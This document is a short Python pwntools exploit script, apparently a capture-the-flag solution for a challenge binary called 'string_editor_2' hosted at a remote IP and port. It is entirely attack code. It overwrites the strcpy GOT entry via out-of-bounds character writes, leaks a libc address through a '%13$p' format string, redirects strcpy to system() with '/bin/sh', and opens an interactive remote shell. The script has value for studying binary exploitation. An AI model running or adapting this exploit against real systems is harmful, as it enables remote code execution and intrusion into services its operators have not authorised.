#!/usr/bin/env python3

from pwn import *

elf = ELF("./string_editor_2")
libc = ELF("./libc.so.6")

#conn = elf.process()
conn = remote("143.244.152.111", 42009)

offset = elf.got['strcpy'] - elf.symbols['target']

def write(i, val):
  conn.sendlineafter("What character would you like to edit? (enter in 15 to see utils)\n", str(i))
  conn.sendlineafter("What character should be in that index?\n", chr(val))

log.info("Writing '%13$p\\x00' to our string")
for index, letter in enumerate("%13$p\x00"):
  write(index, ord(letter))

log.info("Overwriting strcpy() with printf()")
printf_list = []
for n in range(8):
  printf_list.append((elf.symbols["printf"] >> (n*8)) % 256)
for index, b in enumerate(printf_list):
  write(offset+index, b)

log.info("Activating printf(target)")
conn.sendlineafter("What character would you like to edit? (enter in 15 to see utils)\n", "15")
conn.sendline("2")
conn.recvuntil("0x")
leak = int(conn.recv(12), 16)
libc.address = leak - 159923

log.info("Libc base: " + hex(libc.address))
log.info("system(): " + hex(libc.symbols["system"]))

log.info("Writing '/bin/sh\\x00' to our string")
for index, letter in enumerate("/bin/sh\x00"):
  write(index, ord(letter))

log.info("Overwriting strcpy() with system()")
system_list = []
for n in range(8):
  system_list.append((libc.symbols["system"] >> (n*8)) % 256)
for index, b in enumerate(system_list):
  write(offset+index, b)

#gdb.attach(conn)

log.info("Activating system(target)")
conn.sendlineafter("What character would you like to edit? (enter in 15 to see utils)\n", "15")
conn.sendline("2")
conn.recvlines(3)

conn.interactive()
